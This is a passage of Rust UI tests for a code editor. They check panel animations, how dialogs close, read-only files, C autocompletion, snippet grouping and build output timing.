    assert!(![&both, &none, &again, &new].into_iter().any(over));
    let close = |a: &mut App, name: &str| {
        let (p, i) = a.panes.iter().enumerate().find_map(|(p, x)| Some((p, x.tabs.iter().position(|t| t.doc().is_some_and(|d| a.docs[&d].d.title == name))?))).unwrap();
        a.close_tab(p, i);
        frame(a);
    };
    close(&mut a, "one.txt");
    assert!(over(&again) && !over(&both) && !over(&new));
    close(&mut a, "two.txt");
    assert!(over(&both) && !over(&new));
    close(&mut a, "new.txt");
    assert!(over(&new) && !over(&none));
    // What cannot be opened keeps nobody waiting, a folder does.
    std::fs::File::create(d.path().join("huge")).unwrap().set_len((a.settings.max_file_mb + 1) << 20).unwrap();
    let huge = ask(&mut a, &[d.path().join("huge").to_str().unwrap().to_owned()]);
    let folder = ask(&mut a, &[d.path().to_str().unwrap().to_owned()]);
    until(&mut a, "the refusal", |a| a.toasts.iter().any(|t| t.error && t.text.contains("huge")));
    frame(&mut a);
    assert!(over(&huge) && !over(&folder));
    drop(a);
    assert!(over(&folder) && over(&none));
}

/// Frames until nothing asks for another one, and what was measured in each.
fn settle<T>(a: &mut App, f: impl Fn(&App) -> T) -> Vec<T> {
    let (t, mut v) = (Instant::now(), Vec::new());
    loop {
        let out = output(a, vec![]);
        v.push(f(a));
        if out.viewport_output.values().all(|v| v.repaint_delay > Duration::from_millis(100)) { return v; }
        assert!(t.elapsed() < Duration::from_secs(10), "the window never comes to rest");
        std::thread::sleep(Duration::from_millis(8));
    }
}

#[test]
fn panels_slide_and_then_rest() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    steady();
    a.settings.monitoring = false;
    std::fs::write(d.path().join("a.md"), "# Title\n\ntext\n").unwrap();
    a.open(local(&d.path().join("a.md")));
    until(&mut a, "the file", |a| a.doc().is_some_and(|d| d.d.title == "a.md"));
    settle(&mut a, |_| ());
    let left = |a: &App| a.pane_area.x;
    let width = a.ws.layout.sidebar_width;
    let open = left(&a);
    assert!(open >= width);
    for (shown, from, to) in [(false, open, 0.0), (true, 0.0, open)] {
        commands::run(&mut a, Cmd::ToggleSidebar);
        let v = settle(&mut a, left);
        assert!(v.iter().filter(|x| **x > 0.0 && **x < open).count() >= 3, "{v:?}");
        assert!(v.windows(2).all(|w| (w[1] - w[0]) * (to - from) >= 0.0), "{v:?}");
        assert_eq!((*v.last().unwrap(), a.ws.layout.sidebar, a.ws.layout.sidebar_width), (to, shown, width));
    }
    // The preview stays until it is out of sight, and no longer.
    let tab = a.tab().unwrap().id;
    commands::run(&mut a, Cmd::TogglePreview);
    frame(&mut a);
    until(&mut a, "the preview", |a| a.previews.shows(tab));
    settle(&mut a, |_| ());
    commands::run(&mut a, Cmd::TogglePreview);
    let v = settle(&mut a, |a| a.previews.shows(tab));
    assert!(v.iter().filter(|x| **x).count() >= 3 && !v.last().unwrap(), "{v:?}");
    // The find bar too, and the editor has the keyboard again.
    let bottom = |a: &App| a.pane_area.h;
    let full = bottom(&a);
    commands::run(&mut a, Cmd::Find);
    let v = settle(&mut a, bottom);
    assert!(*v.last().unwrap() < full - 20.0, "{v:?}");
    press(&mut a, egui::Key::Escape);
    assert!(a.find.is_none());
    assert_eq!(*settle(&mut a, bottom).last().unwrap(), full);
    // The terminal by its shortcut, from the editor and from itself.
    commands::focus_editor(&mut a);
    settle(&mut a, |_| ());
    let key = |pressed| egui::Event::Key { key: egui::Key::Backtick, physical_key: None, pressed, repeat: false, modifiers: egui::Modifiers { ctrl: !cfg!(target_os = "macos"), command: true, mac_cmd: cfg!(target_os = "macos"), ..Default::default() } };
    for shown in [true, false, true] {
        input(&mut a, vec![key(true), key(false)]);
        assert_eq!(a.ws.layout.terminal, shown);
        let mut v = vec![bottom(&a)];
        for _ in 0..60 { frame(&mut a); v.push(bottom(&a)); }
        assert!(v.windows(2).all(|w| if shown { w[0] >= w[1] } else { w[0] <= w[1] }) && v.iter().filter(|h| **h != v[0] && **h != v[v.len() - 1]).count() >= 3, "{v:?}");
        // A shell may take longer to start than these frames did.
        if shown { until(&mut a, "the keyboard", |a| a.term_focus); }
        assert_eq!((a.term_focus, v[v.len() - 1] == full), (shown, !shown), "the keyboard goes along");
    }
    commands::run(&mut a, Cmd::ToggleTerminal);
    settle(&mut a, |_| ());
    // What the pointer comes to lights up in steps, in the menu bar and the tabs alike.
    let fills = |a: &mut App, at: egui::Pos2| {
        let out = output(a, vec![]);
        let c: Vec<_> = out.shapes.iter().filter_map(|s| match &s.shape { egui::Shape::Rect(r) if r.rect.contains(at) && r.rect.height() < 32.0 && r.rect.width() < 300.0 => Some(r.fill), _ => None }).collect();
        (c, out.viewport_output.values().all(|v| v.repaint_delay > Duration::from_millis(100)))
    };
    a.new_file();
    settle(&mut a, |_| ());
    for name in ["View", "a.md"] {
        let at = texts(&mut a).into_iter().filter(|x| x.0 == name).map(|x| x.1.center()).next_back().unwrap();
        for p in [at, egui::pos2(700.0, 500.0)] {
            input(&mut a, vec![egui::Event::PointerMoved(p)]);
            let (mut v, t) = (Vec::new(), Instant::now());
            loop {
                let (c, rests) = fills(&mut a, at);
                if v.last() != Some(&c) { v.push(c); }
                if rests { break; }
                assert!(t.elapsed() < Duration::from_secs(5), "{name} never comes to rest");
                std::thread::sleep(Duration::from_millis(8));
            }
            assert!(v.len() >= 4, "{name}: {v:?}");
        }
    }
    // Switched off, everything is there at once.
    a.settings.animations = false;
    a.apply_settings();
    frame(&mut a);
    commands::run(&mut a, Cmd::ToggleSidebar);
    frame(&mut a);
    assert_eq!(left(&a), 0.0);
}

#[test]
fn a_click_beside_a_window_closes_it() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    steady();
    let server = HostProfile { id: "s".into(), name: "box".into(), host: "127.0.0.1".into(), port: 9, auth: Auth::AskPassword, ..Default::default() };
    a.engine.put_host(server.clone()).unwrap();
    let beside = |a: &mut App| {
        for _ in 0..3 { frame(a); }
        // Not the second click of a double one.
        later(1.0);
        click(a, egui::pos2(15.0, 400.0), egui::Modifiers::NONE);
        frame(a);
    };
    let open: [(&str, fn(&mut App)); 7] = [
        ("servers", |a| a.show_servers(None)), ("settings", |a| a.show_settings(false)), ("vault", |a| a.show_vault()), ("folder", |a| a.browse_folder(None)),
        ("files", |a| commands::run(a, Cmd::OpenFile)), ("about", |a| commands::run(a, Cmd::About)), ("name", |a| a.input("Name", "", "x", |_, _| panic!("nobody agreed"))),
    ];
    for (name, f) in open {
        f(&mut a);
        frame(&mut a);
        // Inside, it stays.
        later(1.0);
        click(&mut a, egui::pos2(600.0, 400.0), egui::Modifiers::NONE);
        assert_eq!(a.dialogs.len(), 1, "{name}");
        // An open list goes first.
        if egui::Popup::is_any_open(&a.ctx) { beside(&mut a); assert_eq!(a.dialogs.len(), 1, "{name}"); }
        beside(&mut a);
        assert!(a.dialogs.is_empty(), "{name}");
    }
    a.confirm("Sure?", "", "Yes", |_| panic!("nobody agreed"));
    beside(&mut a);
    assert!(a.dialogs.is_empty());
    // What concerns security wants an answer.
    a.consent("Sure?", "", "Yes", |_| panic!("nobody agreed"));
    beside(&mut a);
    assert_eq!(a.dialogs.len(), 1);
    a.dialogs.clear();
    let (tx, mut rx) = tokio::sync::oneshot::channel();
    a.dialogs.push(crate::dialogs::Dialog::ask("s".into(), relay_core::ssh::Question::Secrets { title: "Password".into(), detail: String::new(), prompts: vec![("Password".into(), false)] }, tx));
    beside(&mut a);
    assert!(a.dialogs.len() == 1 && rx.try_recv().is_err());
    a.dialogs.clear();
    // So does a master password that is being typed.
    a.engine.vault.lock().unwrap().lock();
    for typed in [false, true] {
        a.show_vault();
        for _ in 0..3 { frame(&mut a); }
        if typed { input(&mut a, vec![egui::Event::Text("m".into())]); }
        beside(&mut a);
        assert_eq!(a.dialogs.len(), typed as usize);
    }
    a.dialogs.clear();
    // What was typed is thrown away only after a question.
    a.show_servers(Some(HostProfile { name: "other".into(), ..server.clone() }));
    beside(&mut a);
    assert!(matches!(&a.dialogs[..], [crate::dialogs::Dialog::Servers(_), crate::dialogs::Dialog::Consent { .. }]));
    let Some(crate::dialogs::Dialog::Consent { buttons, .. }) = a.dialogs.pop() else { panic!() };
    for b in buttons { (b.1)(&mut a); }
    assert!(a.dialogs.is_empty());
    // A saved password is no change by itself.
    a.engine.put_host(HostProfile { auth: Auth::SavedPassword, ..server.clone() }).unwrap();
    a.show_servers(a.engine.host("s"));
    beside(&mut a);
    assert!(a.dialogs.is_empty());
    // Settings changed right before are kept.
    a.show_settings(false);
    frame(&mut a);
    a.settings.font_size = 21.0;
    beside(&mut a);
    assert!(std::fs::read_to_string(d.path().join("relay/config/settings.json")).unwrap().contains("21.0"));
}

#[test]
fn closing_a_shell_asks_unless_told_not_to() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    assert!(a.settings.ask_before_closing_shell);
    for ask in [true, false] {
        a.settings.ask_before_closing_shell = ask;
        crate::terminal_view::open(&mut a, MachineId::local(), None);
        until(&mut a, "the shell", |a| a.terms.iter().any(|t| t.term.is_some()));
        crate::terminal_view::close_tab(&mut a, 0);
        assert_eq!((a.dialogs.len(), a.terms.len()), if ask { (1, 1) } else { (0, 0) });
        if ask { press(&mut a, egui::Key::Enter); }
        assert!(a.terms.is_empty() && a.dialogs.is_empty() && !a.ws.layout.terminal);
    }
}

#[test]
fn c_is_completed_while_typing() {
    use egui::{Event, Key};
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let dir = d.path().join("src");
    std::fs::create_dir(&dir).unwrap();
    for (f, s) in [("a.c", ""), ("list.h", "int list_sum(void);\n"), ("notes.txt", "")] { std::fs::write(dir.join(f), s).unwrap(); }
    a.open(local(&dir.join("a.c")));
    until(&mut a, "the file", |a| a.doc().is_some_and(|d| d.d.title == "a.c"));
    for _ in 0..3 { frame(&mut a); }
    let write = |a: &mut App, s: &str| for c in s.chars() { input(a, vec![Event::Text(c.into())]); };
    let clear = |a: &mut App| { a.edit(|b| b.set_text("")); press(a, Key::Escape); };
    let src = |a: &App| a.doc().unwrap().d.buffer.text();
    let shown = |a: &mut App, s: &str| texts(a).iter().any(|t| t.0 == s);
    // A directive, then a header of the system.
    write(&mut a, "#inc");
    assert!(shown(&mut a, "include"));
    press(&mut a, Key::Tab);
    write(&mut a, "<std");
    assert!(shown(&mut a, "stdlib.h") && shown(&mut a, "stdio.h"));
    press(&mut a, Key::Enter);
    assert_eq!(src(&a), "#include <stdio.h>");
    // One that lies beside the file.
    press(&mut a, Key::Enter);
    write(&mut a, "#include \"");
    until(&mut a, "the folder", |a| matches!(a.tree.dirs.get(&local(&dir)), Some(Ok(_))));
    write(&mut a, "li");
    assert!(shown(&mut a, "list.h"));
    press(&mut a, Key::Tab);
    assert_eq!(src(&a), "#include <stdio.h>\n#include \"list.h\"");
    // Functions come with their arguments, and tell their header.
    clear(&mut a);
    write(&mut a, "pri");
    assert!(shown(&mut a, "printf") && shown(&mut a, "stdio.h"));
    press(&mut a, Key::Tab);
    write(&mut a, "%d");
    press(&mut a, Key::Tab);
    write(&mut a, ", n");
    press(&mut a, Key::Tab);
    write(&mut a, ";");
    assert_eq!(src(&a), "printf(\"%d\", n);");
    // Once behind the call, Tab is a tab again.
    clear(&mut a);
    write(&mut a, "strl");
    press(&mut a, Key::Tab);
    write(&mut a, "s);");
    press(&mut a, Key::Tab);
    write(&mut a, "x");
    assert!(src(&a).starts_with("strlen(s);") && src(&a).ends_with(" x"), "{:?}", src(&a));
    // Enter after a whole word starts a line.
    clear(&mut a);
    write(&mut a, "do");
    press(&mut a, Key::Enter);
    write(&mut a, "int");
    press(&mut a, Key::Enter);
    assert_eq!(src(&a), "do\nint\n");
    // Nothing in comments and strings, and nothing for members.
    for s in ["// pri", "f(\"pri", "p->pri", "p.pri"] {
        clear(&mut a);
        write(&mut a, s);
        assert!(!shown(&mut a, "printf"), "{s}");
    }
    // A name that is called already gets no second parentheses.
    clear(&mut a);
    a.edit(|b| { b.set_text("(s)"); b.set_sels(vec![relay_core::buffer::Sel::caret(0)]); });
    write(&mut a, "strl");
    press(&mut a, Key::Tab);
    assert_eq!(src(&a), "strlen(s)");
    // Other languages are as they were.
    a.open(local(&dir.join("notes.txt")));
    until(&mut a, "the file", |a| a.doc().is_some_and(|d| d.d.title == "notes.txt"));
    for _ in 0..3 { frame(&mut a); }
    write(&mut a, "pri");
    assert!(!shown(&mut a, "printf"));
}

#[test]
fn any_file_can_be_read_only() {
    use egui::Event;
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let dir = d.path().join("proj");
    std::fs::create_dir_all(dir.join("src")).unwrap();
    std::fs::create_dir(dir.join("other")).unwrap();
    for f in ["src/a.txt", "src/b.txt"] { std::fs::write(dir.join(f), "text").unwrap(); }
    let at = |p: &str| local(&dir.join(p));
    a.ws.add_root(&local(&dir));
    a.open(at("src/a.txt"));
    until(&mut a, "the file", |a| a.doc().is_some_and(|d| d.d.title == "a.txt"));
    for _ in 0..3 { frame(&mut a); }
    let src = |a: &App| a.doc().unwrap().d.buffer.text();
    assert!(!texts(&mut a).iter().any(|t| t.0 == "Read-Only"));
    commands::run(&mut a, Cmd::ToggleReadOnly);
    assert!(a.read_only(&at("src/a.txt")) && !a.read_only(&at("src/b.txt")) && !a.read_only(&at("src")));
    assert!(texts(&mut a).iter().any(|t| t.0 == "Read-Only"));
    // Neither typing nor a command nor a suggestion changes it.
    input(&mut a, vec![Event::Text("x".into())]);
    commands::run(&mut a, Cmd::DuplicateLine);
    commands::run(&mut a, Cmd::Autocomplete);
    assert!(src(&a) == "text" && a.tab().unwrap().view.complete.is_none());
    // It stays where it is, with the folders around it.
    for p in ["src/a.txt", "src"] {
        a.rename(at(p));
        a.delete(vec![at(p)]);
        assert!(a.dialogs.is_empty(), "{p}");
        a.transfer(vec![at(p)], at("other"), true);
        assert!(a.transfers.is_empty(), "{p}");
    }
    assert!(a.toasts.iter().any(|t| t.text.contains("src contains a.txt")));
    a.delete(vec![at("src/b.txt")]);
    assert_eq!(a.dialogs.len(), 1, "others can go");
    a.dialogs.clear();
    // Marked with changes that are not saved, it is not saved by itself either,
    // not even while another workspace is shown.
    commands::run(&mut a, Cmd::ToggleReadOnly);
    input(&mut a, vec![Event::Text("x".into())]);
    assert_eq!(src(&a), "xtext");
    commands::run(&mut a, Cmd::ToggleReadOnly);
    let (doc, home) = (a.doc_id().unwrap(), a.ws.id.clone());
    commands::run(&mut a, Cmd::Save);
    (a.settings.auto_save, a.settings.auto_save_delay_ms) = (relay_core::settings::AutoSave::Delay, 200);
    let wait = |a: &mut App| for _ in 0..80 { frame(a); std::thread::sleep(Duration::from_millis(5)); };
    wait(&mut a);
    a.create_workspace("Other".into());
    wait(&mut a);
    assert!(a.docs[&doc].d.dirty() && !a.docs[&doc].d.saving);
    assert_eq!(std::fs::read_to_string(dir.join("src/a.txt")).unwrap(), "text");
    a.switch_to(&home);
    commands::run(&mut a, Cmd::ToggleReadOnly);
    until(&mut a, "the save", |a| !a.docs[&doc].d.dirty());
    assert_eq!(std::fs::read_to_string(dir.join("src/a.txt")).unwrap(), "xtext");
    // A writable file in a read-only folder; the mark follows when it is renamed,
    // and is there after a restart.
    a.set_read_only(&[local(&dir)], true);
    a.set_read_only(&[at("src/b.txt")], false);
    a.rename(at("src/b.txt"));
    let Some(crate::dialogs::Dialog::Input { ok: Some(f), .. }) = a.dialogs.pop() else { panic!() };
    f(&mut a, "c.txt".into());
    until(&mut a, "the new name", |a| !a.read_only(&at("src/c.txt")));
    assert!(a.read_only(&at("src/b.txt")) && a.read_only(&at("src/a.txt")) && dir.join("src/c.txt").exists());
    let w = relay_core::workspace::Store::new(&a.engine.dirs.config).unwrap().load(&home).unwrap();
    assert!(w.is_read_only(&at("src/a.txt")));
}

#[test]
fn snippets_are_folded_by_language() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    steady();
    a.show_settings(false);
    for _ in 0..3 { frame(&mut a); }
    let press_on = |a: &mut App, s: &str| {
        let p = texts(a).into_iter().rfind(|t| t.0 == s).unwrap_or_else(|| panic!("no {s}")).1.center();
        later(1.0);
        click(a, p, egui::Modifiers::NONE);
        for _ in 0..40 { frame(a); }
    };
    press_on(&mut a, "Snippets");
    let names = |a: &mut App| -> Vec<String> { texts(a).into_iter().map(|t| t.0).filter(|t| t.ends_with(')') && t.contains(" (")).collect() };
    let heads = names(&mut a);
    assert!(heads.windows(2).all(|w| w[0].to_lowercase() <= w[1].to_lowercase()) && heads.contains(&"Rust (2)".into()) && heads.contains(&"Python (2)".into()), "{heads:?}");
    // Folded until one is opened.
    let fields = |a: &mut App| texts(a).iter().filter(|t| t.0 == "Remove").count();
    assert_eq!(fields(&mut a), 0);
    press_on(&mut a, "Rust (2)");
    assert_eq!(fields(&mut a), 2);
    // A new one belongs to the language it was added to.
    press_on(&mut a, "Add");
    assert_eq!((fields(&mut a), a.settings.snippets.last().unwrap().syntax.as_str()), (3, "Rust"));
    press_on(&mut a, "Add Snippet");
    assert!(names(&mut a).contains(&"Any language (1)".into()) && fields(&mut a) == 4);
    // A language is entered as a whole, whatever its case, and takes the snippet along.
    let n = a.settings.snippets.len();
    press_on(&mut a, "Any language");
    for c in ["c", "s", "s"] { input(&mut a, vec![egui::Event::Text(c.into())]); }
    assert!(names(&mut a).contains(&"Any language (1)".into()));
    press(&mut a, egui::Key::Enter);
    for _ in 0..40 { frame(&mut a); }
    assert_eq!(a.settings.snippets[n - 1].syntax, "CSS");
    let heads = names(&mut a);
    assert!(heads.contains(&"CSS (1)".into()) && !heads.iter().any(|h| h.starts_with("Any")) && fields(&mut a) == 4, "{heads:?}");
}

#[cfg(unix)]
#[test]
fn short_builds_tell_milliseconds() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let f = d.path().join("run.sh");
    std::fs::write(&f, "echo hello\n").unwrap();
    a.settings.build_systems = vec![relay_core::build::BuildSystem { name: "sh".into(), cmd: "sh $file".into(), extensions: vec!["sh".into()], ..Default::default() }];
    a.open(local(&f));
    until(&mut a, "the file", |a| a.doc().is_some_and(|d| d.d.title == "run.sh"));
    // A read-only file can be run, unlike one in a read-only folder.
    commands::run(&mut a, Cmd::ToggleReadOnly);
    commands::run(&mut a, Cmd::Build);
    until(&mut a, "the end", |a| a.build.as_ref().is_some_and(|b| !b.running && b.output.trim_end().ends_with(']')));
    let out = a.build.as_ref().unwrap().output.clone();
    assert!(out.starts_with("hello\n\n[finished in ") && (out.trim_end().ends_with(" ms]") || out.trim_end().ends_with(" s]")), "{out}");
    // The command is not in the output, only on the tab.
    let command = &a.build.as_ref().unwrap().command;
    assert!(command.contains("sh ") && command.contains("run.sh"), "{command}");
    let command = command.clone();
    assert!(!texts(&mut a).iter().any(|t| t.0 == command));
    // Let the panel slide to its place first.
    steady();
    for _ in 0..100 { frame(&mut a); }
    let tab = texts(&mut a).into_iter().find(|t| t.0.starts_with("sh — ")).unwrap().1.center();
    input(&mut a, vec![egui::Event::PointerMoved(tab)]);
    assert!((0..200).any(|_| texts(&mut a).iter().any(|t| t.0 == command)), "the tab does not tell its command");
    a.build = None;
    a.set_read_only(&[local(d.path())], true);
    commands::run(&mut a, Cmd::Build);
    for _ in 0..20 { frame(&mut a); }
    assert!(a.build.is_none());
}
